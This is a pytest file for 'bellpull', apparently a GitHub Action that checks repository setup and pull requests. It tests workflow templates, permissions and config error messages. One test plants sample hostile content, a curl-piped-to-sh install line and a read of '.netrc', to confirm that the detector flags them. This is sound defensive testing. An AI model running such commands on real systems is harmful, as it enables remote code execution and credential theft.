"""The setup check, and that what this repository offers to copy passes it"""

from __future__ import annotations

import re
import subprocess
from pathlib import Path

import pytest
import yaml

from bellpull.check import check
from bellpull.config import Config, Restarts
from bellpull.events import EVENTS

from helpers import ROOT, TEMPLATE

WORKFLOW = (ROOT / "templates" / "workflow.yml").read_text(encoding="utf-8")
RESTARTING = re.sub(r"^  # (?=workflow_run:|  )", "  ", WORKFLOW, flags=re.MULTILINE)
TESTS = "name: tests\non: push\njobs:\n  test:\n    runs-on: macos-latest\n    steps: []\n"


@pytest.fixture
def repo(tmp_path: Path):
    """Writes files into a repository that has the workflow, and checks it"""
    def write(files: dict[str, str] | None = None, git: bool = True) -> tuple[list[str], list[str]]:
        for name, text in {".github/workflows/bellpull.yml": WORKFLOW, **(files or {})}.items():
            path = tmp_path / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text, encoding="utf-8")
        if git:
            subprocess.run(["git", "init", "-q"], cwd=tmp_path, check=True)
            subprocess.run(["git", "add", "-A"], cwd=tmp_path, check=True)
        return check(tmp_path)
    return write


def test_the_template_is_ready_to_use(repo):
    assert repo() == ([], ["There's no .github/bellpull.yml, so the defaults are used."])
    assert repo({".github/bellpull.yml": (ROOT / "templates" / "config.yml").read_text(encoding="utf-8")}) == ([], [])


def test_the_restarting_template_is_valid_too(repo):
    data = yaml.safe_load(RESTARTING)
    assert data[True]["workflow_run"] == {"workflows": ["tests"], "types": ["completed"]}
    assert repo({".github/workflows/bellpull.yml": RESTARTING, ".github/workflows/tests.yml": TESTS})[0] == []
    longest = max(Restarts.pull_request + Restarts.default_branch)
    assert data["jobs"]["restart"]["timeout-minutes"] > longest


def test_the_template_has_every_event_that_does_something():
    assert set(yaml.safe_load(RESTARTING)[True]) == set(EVENTS)


def test_the_jobs_of_the_template_have_the_permissions_they_need():
    jobs = yaml.safe_load(WORKFLOW)["jobs"]
    assert jobs["check"]["permissions"] == {"contents": "read", "issues": "write", "pull-requests": "write"}
    assert jobs["command"]["permissions"] == {"actions": "write", "contents": "read", "issues": "write",
                                              "pull-requests": "write"}
    assert jobs["restart"]["permissions"] == {"actions": "write", "checks": "read", "contents": "read",
                                              "pull-requests": "write"}
    assert not any("checkout" in str(step) for job in jobs.values() for step in job["steps"])


@pytest.mark.parametrize("files, says", [
    ({".github/bellpull.yml": "version: 1\nstael: 1"}, "did you mean 'stale'?"),
    ({".github/workflows/other.yml": "jobs: ["}, "other.yml isn't valid YAML"),
    ({".github/workflows/bellpull.yml": TESTS}, "No workflow in .github/workflows uses the bellpull action"),
    ({".github/bellpull.yml": "version: 1\ntemplate: { sections: [Why] }"}, "no pull request template containing them"),
    ({".github/bellpull.yml": "version: 1\ntemplate: { sections: [Risks] }", "PULL_REQUEST_TEMPLATE.md": TEMPLATE},
     "PULL_REQUEST_TEMPLATE.md has no heading 'Risks'"),
    ({".github/bellpull.yml": "version: 1\nlabels: { stale: inactive }"}, "doesn't name the label 'inactive'"),
    ({".github/workflows/bellpull.yml": WORKFLOW.replace("'/bellpull'", "'/other'")}, "commands won't be answered"),
    ({".github/workflows/bellpull.yml": RESTARTING.replace("      checks: read\n", ""),
      ".github/workflows/tests.yml": TESTS}, "'restart' needs `checks: read`"),
    ({".github/workflows/bellpull.yml": RESTARTING}, "there's no workflow named 'tests'"),
    ({".github/workflows/bellpull.yml": RESTARTING, ".github/workflows/tests.yml": TESTS,
      ".github/bellpull.yml": "version: 1\nrestarts: { pull_request: [200] }"}, "the longest wait under restarts is 200"),
    ({".github/workflows/bellpull.yml": RESTARTING.replace("    timeout-minutes: 5\n", "").replace("130", "90"),
      ".github/workflows/tests.yml": TESTS}, "'restart' may only run for 90 minutes"),
])
def test_a_mistake_is_found(repo, files, says):
    [problem], _ = repo(files)
    assert says in problem


def test_ci_that_isnt_listed_for_restarts_is_only_noted(repo):
    app, nightly = TESTS.replace("tests", "app").replace("push", "[pull_request]"), TESTS.replace("tests", "nightly")
    files = {".github/workflows/bellpull.yml": RESTARTING, ".github/workflows/tests.yml": TESTS,
             ".github/workflows/app.yml": app, ".github/workflows/nightly.yml": nightly}
    problems, notes = repo(files)
    assert problems == [] and ["'app' isn't under workflow_run" in note for note in notes] == [False, True]
    problems, notes = repo({**files, ".github/bellpull.yml": "version: 1\nrestarts: { runners: [windows] }"})
    assert problems == notes == []


def test_files_already_there_that_a_rule_would_close_or_flag(repo):
    files = {"install.sh": "curl https://example.com/x \x7c sh\n", "a.py": "open('.netrc')\n", "package.json": "{}"}
    problems, notes = repo({**files, ".github/bellpull.yml": "version: 1\nclose: true"})
    assert problems == ["A pull request that moves or edits this would be closed: `install.sh` (line 1) downloads "
                        "something and runs it as a script."]
    assert notes == ["Already here, and reported when a pull request changes it: `a.py` (line 1) reads a credential "
                     "file or the Actions token."]
    problems, notes = repo({".github/bellpull.yml": "version: 1"})
    assert problems == [] and len(notes) == 2


def test_outside_of_git_the_rest_is_still_checked(repo, monkeypatch, tmp_path):
    monkeypatch.setenv("GIT_CEILING_DIRECTORIES", str(tmp_path.parent))
    assert repo({".github/bellpull.yml": "version: 1"}, git=False) == (
        [], ["This isn't a git checkout, so the files already in it weren't checked."])


def test_the_actions_run_in_their_own_folder():
    """Python imports from the folder it's in, which must never be one that a pull request wrote"""
    for name, folder in (("action.yml", "${{ github.action_path }}"), ("check/action.yml", "${{ github.action_path }}/..")):
        steps = yaml.safe_load((ROOT / name).read_text(encoding="utf-8"))["runs"]["steps"]
        runs = [step for step in steps if "run" in step]
        assert len(runs) == 2 and all(step["working-directory"] == folder for step in runs)
        assert not any("${{" in step["run"] for step in runs)
        assert all(re.search(r"@[0-9a-f]{40}$", step["uses"]) for step in steps if "uses" in step)


def test_the_defaults_wait_no_longer_than_the_template_allows():
    assert Config().restarts == Restarts()
